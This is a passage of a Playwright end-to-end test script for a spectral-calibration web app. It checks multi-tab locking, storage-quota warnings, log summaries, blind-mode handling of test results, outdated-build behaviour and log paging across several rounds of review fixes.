  await tabA.evaluate(() => (document.getElementById("file-status").textContent = ""));
  const opening = tabA.setInputFiles("#analysis-open", { name: "slow.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(fileA)) });
  await tabA.waitForFunction(() => document.body.dataset.busy === "1", null, { timeout: 30000 });
  await exclude2(tabB, "C9", "during the fit");
  await opening;
  await tabA.waitForFunction(() => document.getElementById("file-status").textContent !== "", null, { timeout: 60000 });
  await cdp.send("Emulation.setCPUThrottlingRate", { rate: 1 });
  await idle(tabA);
  await tabA.waitForTimeout(500);
  await idle(tabA);
  const shown3 = await tabA.evaluate(() => [globalThis.patworksPage.numbers().excludedIds, globalThis.patworksPage.invariant().ok]);
  check(
    "review6 3: when another tab decides during a file's fit, the opening tab's model and settings end on the replay of the log, with no broken invariant",
    [shown3[1], JSON.stringify(shown3[0]) === JSON.stringify(await excludedNow(tabB))],
    [true, true],
  );
  await context.close();
}
// 4: another study's logs are summarised (its exclusions kept), not removed.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  const [csv6] = await Promise.all([tab.waitForEvent("download"), tab.locator("#script-example").tap()]);
  await tab.setInputFiles("#spectra-open", { name: "beer-copy.csv", mimeType: "text/csv", buffer: Buffer.from(await readFile(await csv6.path(), "utf8")) });
  await tab.waitForFunction(() => /^Opened beer-copy\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  for (const id of ["C4", "C6", "C8", "C10", "C12"]) await exclude2(tab, id, "in the copy, a long reason to take some room");
  for (const id of ["C4", "C6", "C8"]) {
    await tab.locator(`#curation-list button[data-key="restore:${id}"]`).click();
    await idle(tab);
  }
  const copyKey = (await tab.evaluate(() => globalThis.patworksPage.numbers())).key;
  await tab.locator("#study-beer").tap();
  await idle(tab);
  await fillStorage(tab);
  await exclude2(tab, "C7");
  const offer = tab.locator("#storage-warning button", { hasText: "Save the history of beer-copy.csv, then summarise its logs" });
  const offered = await offer.count();
  const removal = await tab.locator("#storage-warning button", { hasText: "remove them" }).count();
  const history6 = tab.waitForEvent("download");
  await offer.click();
  await answer(tab, true);
  await history6;
  const other6 = await storedOf(tab, "curation", copyKey);
  await freeStorage(tab);
  await tab.setInputFiles("#spectra-open", { name: "beer-copy.csv", mimeType: "text/csv", buffer: Buffer.from(await readFile(await csv6.path(), "utf8")) });
  await tab.waitForFunction(() => /^Opened beer-copy\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  check(
    "review6 4: another study's logs are summarised after saving their history, and its exclusions stay (no removal is offered)",
    [offered, removal, other6.curation.filter((e) => !e.imported).map((e) => e.action), await excludedNow(tab)],
    [1, 0, ["summary"], ["C10", "C12"]],
  );
  check(
    "review6 4: ... and the summary says that test results had been seen, as every entry it replaces did (this study never had blind mode on)",
    [other6.exposures.length, other6.curation.find((e) => e.action === "summary").testSeen, /Summary of 8 earlier entries.*; test results had been seen/.test((await tab.evaluate(() => globalThis.patworksPage.logLines("curation"))).join("\n"))],
    [0, true, true],
  );
  await context.close();
}
// ... and what a question asks about one study is not done to another that came on screen while it was open (a file chosen before opens then), nor to that one as "another study".
for (const asked of ["summarise this study's logs", "Save the history of beer, then summarise its logs"]) {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  const busyLog = async (prefix) => {
    for (const n of [4, 6, 8]) await exclude2(tab, `${prefix}${n}`, "a long reason to take some room in the log of this study");
    for (const n of [4, 6]) {
      await tab.locator(`#curation-list button[data-key="restore:${prefix}${n}"]`).click();
      await idle(tab);
    }
  };
  await busyLog("C");
  const rows = Array.from({ length: 30 }, (_, i) => [`S${i}`, i < 22 ? "calibration" : "test", (i * 7) % 11, ...Array.from({ length: 12 }, (_, j) => Math.sin(i * 1.3 + j) + j * ((i * 7) % 11) * 0.1)].join(","));
  const file = Buffer.from([["id", "role", "y", ...Array.from({ length: 12 }, (_, j) => 1000 + 10 * j)].join(","), ...rows].join("\n"));
  await tab.setInputFiles("#spectra-open", { name: "asked.csv", mimeType: "text/csv", buffer: file });
  await tab.waitForFunction(() => /^Opened asked\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  await busyLog("S");
  await fillStorage(tab);
  await exclude2(tab, "S10");
  const records = () => tab.evaluate(() => Object.entries(localStorage).filter(([key]) => /:logs:v4$/.test(key)).sort().join("\n"));
  const before = await records();
  await tab.locator("#storage-warning button", { hasText: asked }).click();
  await tab.locator("#ask[open]").waitFor();
  await tab.evaluate(() => document.getElementById("study-beer").click());
  await tab.waitForFunction(() => globalThis.patworksPage.split().key === "beer" && globalThis.patworksPage.numbers());
  await answer(tab, true);
  await tab.waitForFunction(() => /opened before it could be stored/.test(document.getElementById("curation-status").textContent), null, { timeout: 10000 }).catch(() => {});
  check(`two studies: "${asked}" asked for on another study and answered once beer is on screen: no log changes, and the page says so`, [(await records()) === before, /summarised: .*opened before it could be stored\. Nothing changed\.$/.test(await tab.textContent("#curation-status"))], [true, true]);
  // Beer opened in the moment between the summary being stored and the page hearing of it: it is not said that nothing was.
  await tab.setInputFiles("#spectra-open", { name: "asked.csv", mimeType: "text/csv", buffer: file });
  await tab.waitForFunction(() => globalThis.patworksPage.split().key !== "beer" && globalThis.patworksPage.numbers(), null, { timeout: 30000 });
  await idle(tab);
  await exclude2(tab, "S12");
  await tab.locator("#storage-warning button", { hasText: asked }).click();
  await tab.locator("#ask[open]").waitFor();
  await tab.evaluate(() => {
    const request = navigator.locks.request.bind(navigator.locks);
    navigator.locks.request = async (...args) => {
      navigator.locks.request = request;
      const done = await request(...args);
      globalThis.storedNow = true;
      await new Promise((resolve) => (globalThis.tellPage = resolve));
      return done;
    };
  });
  await tab.evaluate(() => document.getElementById("ask-yes").click()); // (a click of Playwright's would wait for the page to be idle)
  await tab.waitForFunction(() => globalThis.storedNow, null, { timeout: 30000 });
  await tab.evaluate(() => document.getElementById("study-beer").click());
  await tab.waitForFunction(() => globalThis.patworksPage.split().key === "beer" && globalThis.patworksPage.numbers());
  await tab.evaluate(() => globalThis.tellPage());
  await idle(tab);
  check(`two studies: "${asked}", and beer opened just after that was stored: it is, and the page does not say that it was not`, [(await records()) !== before && /"action":"summary"/.test(await records()), /could not|opened before it could be stored/.test(await tab.textContent("#curation-status"))], [true, false]);
  await context.close();
}
// 5: the warning tells the real situation; it clears once a remedy freed room; a file that can never fit is refused at once.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  const own6 = await saveFrom(tab);
  const some6 = { ...own6, blind: { ...own6.blind, exposures: [...own6.blind.exposures, ...Array.from({ length: 400 }, (_, i) => ({ at: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(), how: "seen after locking", model: `copied ${i} ${"m".repeat(150)}`, key: `c${i}` }))] } };
  await openIn(tab, "some-copied.json", some6);
  await fillStorage(tab);
  await exclude2(tab, "C7");
  const warning6 = await tab.textContent("#storage-warning");
  await tab.locator("#storage-warning button", { hasText: "Remove copied entries" }).click();
  await answer(tab, true);
  check(
    "review6 5: with other pages' data filling the site's storage the warning says so; after Remove copied entries freed room it is gone at once",
    [/Most of it is kept by other pages on this address/.test(warning6), await tab.isVisible("#storage-warning")],
    [true, false],
  );
  await freeStorage(tab);
  const huge = { ...own6, blind: { ...own6.blind, exposures: Array.from({ length: 30000 }, (_, i) => ({ at: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(), how: "seen after locking", model: `view ${i} ${"m".repeat(150)}`, key: `h${i}` })) } };
  const start6 = Date.now();
  const hugeStatus = await openIn(tab, "huge.json", huge);
  check(
    `review6 5, 7; review7 7: a file whose logs could never fit is refused at once (${Date.now() - start6} ms), with its size and the room its logs would need, in plain words, without asking`,
    [/^huge\.json \([\d.]+ MB\) was not opened: its logs alone would need [\d.]+ MB of this browser's storage for this site \(the browser stores two bytes per character\), more than the 10\.5 MB it keeps for a site/.test(hugeStatus), await tab.locator("#ask[open]").count(), Date.now() - start6 < 3000],
    [true, 0, true],
  );
  await context.close();
}
// 6: a record (or a tab) of a newer build: this page stops writing and asks to be reloaded.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  const other = await context.newPage();
  await other.goto(`${origin}/sw.js`);
  await other.evaluate(() => new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: 6 }));
  await tab.waitForTimeout(300);
  // Nothing but Reload can be used (the decision form is inert).
  check(
    "review6 6: when a newer build announces itself, this page says to reload and writes nothing",
    [await tab.isVisible("#outdated"), await tab.evaluate(() => Boolean(document.getElementById("exclude-id-button").closest("[inert]"))), await excludedNow(tab), await storedOf(tab, "curation")],
    [true, true, [], null],
  );
  await context.close();
}
// 7: opening this browser's own large file after a summary stays under a second.
{
  /**
   * openIn(), and how long the page took: from its own event that a file was chosen until it says what became of it and is idle.
   * (Not from this script's call: to hand a file of some MB over to the browser takes nearly as long, and longer while the machine is busy.)
   */
  const openTimed = async (target, name, json) => {
    await target.evaluate(() => {
      globalThis.openTook = null;
      document.getElementById("analysis-open").addEventListener("change", () => {
        const from = performance.now();
        const status = document.getElementById("file-status");
        new MutationObserver((_, seen) => {
          if (status.textContent === "" || document.body.dataset.busy) return;
          globalThis.openTook = Math.round(performance.now() - from);
          seen.disconnect();
        }).observe(document.body, { subtree: true, childList: true, characterData: true, attributes: true, attributeFilter: ["data-busy"] });
      }, { capture: true, once: true });
    });
    const status = await openIn(target, name, json);
    await target.waitForFunction(() => globalThis.openTook !== null, null, { timeout: 30000 });
    return [status, await target.evaluate(() => globalThis.openTook)];
  };
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  const secretHex = "ab".repeat(32);
  // 7,000 per log: about as much as this site's storage holds (localStorage, about 5 million characters).
  const logs = signedLogs(secretHex, 7000);
  await tab.evaluate(([hex, record]) => {
    localStorage.setItem("patworks-online:secret", hex);
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 4, schema: 4, generation: 0, audit: true, blind: false, revealed: false, ...record }));
  }, [secretHex, logs]);
  await ready(tab, `${origin}/?lv=4`);
  const own7 = await saveFrom(tab);
  check("review6 7: the seeded entries are this browser's own (signed as the page signs them)", (await storedOf(tab, "curation")).curation.filter((e) => !e.imported).length >= 7000, true);
  const [status7b, openTime] = await openTimed(tab, "own-7000.json", own7);
  check(`review6 7: opening this browser's own file with 7,000 entries per log took ${openTime} ms (under 1 s)`, [/^Opened own-7000\.json/.test(status7b), openTime < 1000], [true, true]);
  // The stored logs lost (the secret kept): every entry of the file is checked, with WebCrypto, and comes back as this browser's own.
  await tab.evaluate(() => localStorage.removeItem("patworks-online:beer:logs:v4"));
  await tab.reload();
  await tab.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(tab);
  const [, verifyTime] = await openTimed(tab, "own-7000-again.json", own7);
  const back7 = await storedOf(tab, "curation");
  check(
    `review6 7: …and with the stored logs lost, verifying all 14,000 signatures and opening took ${verifyTime} ms (under 2 s); they are own again`,
    [back7.curation.filter((e) => !e.imported).length >= 7000, back7.exposures.filter((e) => !e.imported).length >= 7000, verifyTime < 2000],
    [true, true, true],
  );
  await context.close();
}
// 8: every entry of a long log can be read in full (pages, full text, its place in the whole) and downloaded.
{
  const context = await browser.newContext({ ...devices["iPhone 13"] });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  await tab.evaluate((record) => localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 4, schema: 4, generation: 0, audit: true, blind: false, revealed: false, ...record })), signedLogs("cd".repeat(32), 450));
  await ready(tab, `${origin}/?lv=4`);
  await tab.locator("#blind-earlier").tap();
  const row = tab.locator("#blind-status li").first();
  const styles = await row.evaluate((li) => [getComputedStyle(li).whiteSpace, getComputedStyle(li).textOverflow, li.getAttribute("aria-posinset"), li.getAttribute("aria-setsize"), li.title]);
  const [logCsvFile] = await Promise.all([tab.waitForEvent("download"), tab.locator("#blind-status button", { hasText: "Download the log (CSV)" }).tap()]);
  const logTable = parseCsv(await readFile(await logCsvFile.path(), "utf8"));
  check(
    "review6 8: a long log pages through every entry in full text (no tooltip-only content), with each entry's place, and downloads as CSV",
    [styles[0] !== "nowrap", styles[1], Number(styles[2]) >= 1, styles[3], styles[4], logTable.header.join(","), logTable.rows.length >= 450],
    [true, "clip", true, String(await tab.evaluate(() => globalThis.patworksPage.state().exposures.length)), "", "n,time,kind,subject,reason,test_seen,by_opening,saved_in,recorded,from_file,notes", true],
  );
  await context.close();
}

// ------------------------------------------------------------------
// Round 7 of review (each of these failed on 82e563b).
// Another page that holds this study's lock until told: decisions and commits queue behind it, in order.
const lockHolder = async (context) => {
  const holder = await context.newPage();
  await holder.goto(`${origin}/sw.js`);
  await holder.evaluate(() => new Promise((held) => navigator.locks.request("patworks-online:beer", () => (held(), new Promise((release) => (window.release = release))))));
  return {
    pending: async (n) => {
      for (let i = 0; i < 600; i++) {
        if ((await holder.evaluate(() => navigator.locks.query().then((q) => q.pending.length))) >= n) return true;
        await holder.waitForTimeout(50);
      }
      return false;
    },
    release: () => holder.evaluate(() => window.release()),
    // Ask for the lock again (queued behind what waits now); resolves once it is held.
    again: () =>
      holder.evaluate(() => {
        window.heldAgain = new Promise((held) => navigator.locks.request("patworks-online:beer", () => (held(), new Promise((release) => (window.releaseAgain = release)))));
      }),
    heldAgain: () => holder.evaluate(() => window.heldAgain),
    releaseAgain: () => holder.evaluate(() => window.releaseAgain()),
    page: holder,
  };
};
// A decision started without waiting for the page to settle (its write waits for the lock).
const startExclusion = (target, id, reason) =>
  target.evaluate(([id, reason]) => {
    document.getElementById("curation-form-panel").open = true;
    document.getElementById("exclude-id").value = id;
    document.getElementById("exclude-id-reason").value = reason;
    document.getElementById("exclude-id-button").click();
  }, [id, reason]);
// A saved analysis opened without waiting for the page to settle.
const startOpening = (target, name, json) =>
  target.evaluate(([name, text]) => {
    const input = document.getElementById("analysis-open");
    const files = new DataTransfer();
    files.items.add(new File([text], name, { type: "application/json" }));
    input.files = files.files;
    input.dispatchEvent(new Event("change", { bubbles: true }));
  }, [name, JSON.stringify(json)]);
const shownAndState = (target) =>
  target.evaluate(() => {
    const p = globalThis.patworksPage;
    return { screen: p.numbers().excludedIds, state: p.state().excluded.map((e) => e.id), invariant: p.invariant().ok };
  });
const consoleErrors = (pages, label) => {
  const list = [];
  for (const target of pages) {
    target.on("console", (message) => message.type() === "error" && list.push(message.text()) && errors.push(`${label}: ${message.text()}`));
    target.on("pageerror", (error) => list.push(error.message) && errors.push(`${label}: ${error.message}`));
  }
  return list;
};
// 1: another tab writes after a file's fit and before its commit: the screen's model ends on the replay of the log.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabA = await context.newPage();
  const tabB = await context.newPage();
  const errors7 = consoleErrors([tabA, tabB], "review7 1");
  await ready(tabA, `${origin}/?lv=4`);
  await ready(tabB, `${origin}/?lv=4`);
  const file7 = await saveFrom(tabB);
  file7.settings.excluded = [{ id: "C5", reason: "from the file" }];
  const lock = await lockHolder(context);
  // A's decision queues first, then this page again; B's file is fitted, and its commit queues last.
  await startExclusion(tabA, "C9", "A, while B opens a file");
  await lock.pending(1);
  await lock.again();
  await lock.pending(2);
  await tabB.evaluate(() => (document.getElementById("file-status").textContent = ""));
  await startOpening(tabB, "colleague7.json", file7);
  const queued = await lock.pending(3);
  // A writes; B hears of it while its commit still waits.
  await lock.release();
  await lock.heldAgain();
  await tabB.waitForTimeout(600);
  await lock.releaseAgain();
  await tabB.waitForFunction(() => /colleague7\.json/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  for (const t of [tabA, tabB, tabA, tabB]) await idle(t);
  await tabB.waitForTimeout(800);
  for (const t of [tabA, tabB]) await idle(t);
  const viewB = await shownAndState(tabB);
  const viewA = await shownAndState(tabA);
  check(
    "review7 1: when another tab writes after a file's fit and before its changes are stored, the model on screen is refitted to the replay of the log (screen = state = log, in both tabs)",
    [queued, viewB, viewA, errors7],
    [true, { screen: ["C5"], state: ["C5"], invariant: true }, { screen: ["C5"], state: ["C5"], invariant: true }, []],
  );
  await context.close();
}
// 2: a page marked outdated hides test results, offers no Lock, refuses decisions saying why, and opens nothing.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  const errors7 = consoleErrors([tab], "review7 2");
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  const shownBefore = (await tab.evaluate(() => globalThis.patworksPage.numbers().rmsep)) !== null;
  const storedBefore = await storedOf(tab, "exposures");
  const lock = await lockHolder(context);
  await startExclusion(tab, "C9", "decided just before the update");
  await lock.pending(1);
  await lock.page.evaluate(() => new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: 6 }));
  await tab.locator("#outdated").waitFor();
  await lock.release();
  // (round 8) The decision under way when the page turned outdated is completed; a new one is refused.
  await tab.waitForFunction(() => /^C9 (excluded|was not excluded)/.test(document.getElementById("curation-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  await startExclusion(tab, "C11", "decided after the update");
  await tab.waitForFunction(() => /C11 was not excluded/.test(document.getElementById("curation-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  const view = await tab.evaluate(() => ({
    rmsep: globalThis.patworksPage.numbers().rmsep,
    tile: document.getElementById("tile-rmsep").textContent,
    lock: !document.getElementById("reveal").hidden || !document.getElementById("reblind").hidden,
    inert: ["controls", "exclude-id-button", "analysis-open", "spectra-open", "script-run", "blind", "analysis-save"].map((id) => Boolean(document.getElementById(id)?.closest("[inert]"))),
    reload: !document.getElementById("outdated-reload").closest("[inert]"),
    bar: document.getElementById("outdated").textContent,
    status: document.getElementById("curation-status").textContent,
    warning: !document.getElementById("storage-warning").hidden,
  }));
  const storedAfter = await storedOf(tab, "exposures");
  // A tab opened while the stored record is of a newer build: outdated from the start, with nothing of the test set shown.
  const fresh = await context.newPage();
  consoleErrors([fresh], "review7 2");
  await fresh.goto(`${origin}/sw.js`);
  await fresh.evaluate(() => {
    const record = JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4"));
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ ...record, schema: 6 }));
  });
  await ready(fresh, `${origin}/?lv=4`);
  const freshView = await fresh.evaluate(() => [globalThis.patworksPage.numbers().rmsep, !document.getElementById("outdated").hidden, document.getElementById("reveal").hidden]);
  check(
    "review7 2, review8 1: a page told that a newer build runs hides test results, offers no Lock, completes the decision already under way but refuses a new one because it is outdated (not 'storage is full'), leaves Reload (and Save analysis) the only actions, and logs nothing new",
    [
      shownBefore,
      view.rmsep,
      view.tile,
      view.lock,
      view.inert,
      view.reload,
      /This page was updated in another tab — reload to continue\./.test(view.bar) && !/logs are kept/.test(view.bar),
      /^C11 was not excluded: this page was updated in another tab — reload to continue\. Nothing changed\.$/.test(view.status),
      view.warning,
      storedAfter.exposures.filter((e) => !/after test results were seen$/.test(e.how)).length === storedBefore.exposures.length && storedAfter.curation.filter((e) => !e.imported).map((e) => e.id).join() === [...storedBefore.curation.filter((e) => !e.imported).map((e) => e.id), "C9"].join(),
      freshView,
      errors7,
    ],
    [true, null, "hidden", false, [true, true, true, true, true, true, false], true, true, true, false, true, [null, true, true], []],
  );
  await context.close();
}
// 3, 9: entries another tab makes while the summary question is open are in the saved file; the summary's file is in saved_in.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabA = await context.newPage();
  const tabB = await context.newPage();
  await ready(tabA, `${origin}/?lv=4&blind=1`);
  await tabA.locator("#reveal").click();
  for (const lv of ["5", "6", "7", "8", "9", "3", "2", "1", "10", "8"]) await tabA.selectOption("#lv", lv);
  await ready(tabB, `${origin}/?lv=4`);
  await fillStorage(tabA);
  await exclude2(tabA, "C7");
  const saving = tabA.waitForEvent("download");
  await tabA.locator("#storage-warning button", { hasText: "Save analysis, then summarise" }).click();
  await tabA.locator("#ask[open]").waitFor();
  await freeStorage(tabB);
  await exclude2(tabB, "C9", "B, while A is asked");
  await tabB.selectOption("#lv", "6");
  const shownInB = await tabB.evaluate(() => globalThis.patworksPage.state().exposures.findLast((e) => !e.imported));
  await answer(tabA, true);
  const savedFile = await saving;
  const saved7 = JSON.parse(await readFile(await savedFile.path(), "utf8"));
  await idle(tabA);
  const csv7 = parseCsv(await tabA.evaluate(() => globalThis.patworksPage.logCsv?.("curation") ?? "n\n"));
  const summaryRow = csv7.rows.find((row) => row[csv7.header.indexOf("kind")] === "summary");
  check(
    "review7 3, 9: what another tab recorded while the summary question was open is in the file saved for the summary; the summary row's file is in saved_in, not by_opening",
    [
      saved7.curation.log.some((e) => e.reason === "B, while A is asked"),
      saved7.blind.exposures.some((e) => e.key === shownInB?.key && e.at === shownInB?.at),
      csv7.header.join(","),
      summaryRow?.[csv7.header.indexOf("by_opening")],
      summaryRow?.[csv7.header.indexOf("saved_in")],
    ],
    [true, true, "n,time,kind,subject,reason,test_seen,by_opening,saved_in,recorded,from_file,notes", "", savedFile.suggestedFilename()],
  );
  await context.close();
}
// 4: without Web Locks, a write that merges another tab's decision makes the page follow it at once.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  await context.addInitScript(() => Object.defineProperty(Navigator.prototype, "locks", { get: () => undefined, configurable: true }));
  const tabA = await context.newPage();
  const tabB = await context.newPage();
  // B hears of A's decision only through its own write (its storage event is late).
  await tabB.addInitScript(() => {
    const add = window.addEventListener;
    window.addEventListener = function (type, ...rest) {
      return type === "storage" ? undefined : add.call(this, type, ...rest);
    };
  });
  const errors7 = consoleErrors([tabA, tabB], "review7 4");
  await ready(tabA, `${origin}/?lv=4`);
  await ready(tabB, `${origin}/?lv=4&blind=1`);
  await tabB.locator("#reveal").click();
  await exclude2(tabA, "C9", "A, without locks");
  await tabB.selectOption("#lv", "6"); // B logs what it shows: its write merges A's decision
  await idle(tabB);
  await tabB.waitForTimeout(300);
  await idle(tabB);
  const viewB = await shownAndState(tabB);
  check(
    "review7 4: without Web Locks, a tab whose write takes in another tab's decision follows it (exclusions and model) at once, with no broken invariant",
    [viewB, errors7],
    [{ screen: ["C9"], state: ["C9"], invariant: true }, []],
  );
  await context.close();
}
// 5, 9: after another study's logs are summarised, the warning is gone and decisions are stored; that summary names the downloaded file.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  const secretHex = "ef".repeat(32);
  await tab.evaluate(([hex, record]) => {
    localStorage.setItem("patworks-online:secret", hex);
    localStorage.setItem("patworks-online:zzz-other:logs:v4", JSON.stringify({ v: 4, schema: 4, name: "Other study", generation: 0, audit: true, blind: true, revealed: true, ...record }));
  }, [secretHex, signedLogs(secretHex, 2000, "zzz-other")]);
  await ready(tab, `${origin}/?lv=4`);
  await exclude2(tab, "C3", "stored before storage filled"); // this study has a stored record
  await fillStorage(tab);
  await exclude2(tab, "C7"); // refused: the warning offers the other study's summary
  const refused = await tab.isVisible("#storage-warning");
  const history = tab.waitForEvent("download");
  await tab.locator("#storage-warning button", { hasText: "Save the history of Other study, then summarise its logs" }).click();
  await answer(tab, true);
  await history;
  await idle(tab);
  const warningAfter = await tab.isVisible("#storage-warning");
  await exclude2(tab, "C9", "after the room was freed");
  const other = await storedOf(tab, "curation", "zzz-other");
  await freeStorage(tab);
  check(
    "review7 5, 9: once another study's logs are summarised the storage warning is gone and the next decision is stored; that summary's blind-mode kind names the downloaded log file",
    [refused, warningAfter, await excludedNow(tab), (await storedOf(tab, "curation")).curation.some((e) => e.id === "C9"), other.exposures.filter((e) => !e.imported).map((e) => e.how)],
    [true, false, ["C3", "C9"], true, ["earlier entries summarised (kept in full in a downloaded log file)"]],
  );
  await context.close();
}
// 6: paging a log with the keyboard keeps the focus on the pager when the button pressed becomes disabled.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 } });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  await tab.evaluate((record) => localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 4, schema: 4, generation: 0, audit: true, blind: false, revealed: false, ...record })), signedLogs("cd".repeat(32), 450));
  await ready(tab, `${origin}/?lv=4`);
  const focused = () => tab.evaluate(() => document.activeElement?.id ?? "");
  await tab.locator("#blind-earlier").press("Enter");
  const middle = await focused();
  await tab.locator("#blind-earlier").press("Enter"); // the first page: Earlier is now disabled
  const first = await focused();
  await tab.locator("#blind-latest").press("Enter"); // Latest is now disabled
  const latest = await focused();
  check("review7 6: the log pager keeps the keyboard focus on an enabled button (never the page body)", [middle, first, latest], ["blind-earlier", "blind-later", "blind-earlier"]);
  await context.close();
}
// 7, 8: a file refused for want of room says so in plain words and shows the controls that make room; after them it opens.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  const secretHex = "ab".repeat(32);
  await tab.evaluate(([hex, record]) => {
    localStorage.setItem("patworks-online:secret", hex);
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 4, schema: 4, generation: 0, audit: true, blind: false, revealed: false, ...record }));
  }, [secretHex, signedLogs(secretHex, 6000)]);
  await ready(tab, `${origin}/?lv=4`);
  const own7 = await saveFrom(tab);
  const room7 = {
    ...own7,
    blind: { ...own7.blind, exposures: Array.from({ length: 12000 }, (_, i) => ({ at: new Date(Date.UTC(2025, 0, 1) + i * 1000).toISOString(), how: "seen after locking", model: `colleague ${i} ${"m".repeat(150)}`, key: `r${i}` })) },
  };
  const status7 = await openIn(tab, "room.json", room7);
  const warning7 = (await tab.isVisible("#storage-warning")) ? await tab.textContent("#storage-warning") : "";
  const offer7 = tab.locator("#storage-warning button", { hasText: "Save analysis, then summarise this study's logs" });
  const offered7 = await offer7.isVisible();
  let reopened = "";
  if (offered7) {
    const saving7 = tab.waitForEvent("download");
    await offer7.click();
    await answer(tab, true);
    await saving7;
    reopened = await openIn(tab, "room.json", room7, { answer: true });
  }
  check(
    "review7 7, 8: a file refused for want of room gives its size and the room its log entries would need in plain words, shows the storage panel with what makes room, and opens after it",
    [
      /^room\.json \([\d.]+ MB\) was not opened: its log entries would need [\d.]+ MB more of this browser's storage for this site, which \(about 10\.5 MB\) already holds [\d.]+ MB\. The storage panel now offers what makes room/.test(status7),
      /There is not room in this browser's storage for this site to open room\.json\. Nothing was changed\./.test(warning7),
      offered7,
      /^Opened room\.json/.test(reopened),
      await tab.isVisible("#storage-warning"),
    ],
    [true, true, true, true, false],
  );
  await context.close();
}
// 10: a summary in the previous build's record (…:logs:v3) is never taken as this browser's own.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  const t1 = Date.UTC(2026, 5, 1);
  const t2 = t1 + 60000;
  await tab.evaluate(([t1, t2]) => {
    const flags = { generation: 0, audit: false, blind: false, revealed: false, exposures: [] };
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 4, schema: 4, ...flags, curation: [{ at: new Date(t1).toISOString(), seq: t1, action: "excluded", id: "C9", reason: "new build", testSeen: false }] }));
    localStorage.setItem(
      "patworks-online:beer:logs:v3",
      JSON.stringify({ v: 3, ...flags, curation: [{ at: new Date(t2).toISOString(), seq: t2, action: "summary", excluded: [{ id: "C5", reason: "old build" }], ranges: [], covers: { seq: t1 - 1, count: 30 }, reason: "", testSeen: false, file: "old.json" }] }),
    );
  }, [t1, t2]);
  await ready(tab, `${origin}/?lv=4`);
  const summary10 = await tab.evaluate(() => globalThis.patworksPage.state().curationLog.find((e) => e.action === "summary"));
  check(
    "review7 10: a summary written by the previous build (…:logs:v3) is kept as a copied entry and never sets this browser's exclusions",
    [await excludedNow(tab), summary10?.imported],
    [["C9"], "an earlier test build of this page"],
  );
  await context.close();
}

// ------------------------------------------------------------------
// Round 8 of review (each of these failed on 4d35d2d).
const ownHows = (record) => (record?.exposures ?? []).filter((e) => !e.imported).map((e) => e.how);
// 1: entries owed for results already shown are stored even when the page turns outdated before its write.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  // (a) Lock waits for the study's lock; a newer build announces itself meanwhile.
  const tabA = await context.newPage();
  const errors8 = consoleErrors([tabA], "review8 1a");
  await ready(tabA, `${origin}/?lv=4&blind=1`);
  const lockA = await lockHolder(context);
  await tabA.evaluate(() => document.getElementById("reveal").click());
  await lockA.pending(1);
  const shownA = await tabA.evaluate(() => globalThis.patworksPage.numbers().rmsep !== null);
  await lockA.page.evaluate(() => new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: 6 }));
  await tabA.locator("#outdated").waitFor();
  await lockA.release();
  await tabA.waitForTimeout(500);
  await idle(tabA);
  const storedA = ownHows(await storedOf(tabA, "exposures"));
  await lockA.page.close();
  // After Reload (no newer build any more), the page's blind log still has it.
  await tabA.reload();
  await tabA.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(tabA);
  const reloadedA = await tabA.evaluate(() => globalThis.patworksPage.state().exposures.filter((e) => !e.imported).map((e) => e.how));
  await tabA.close();
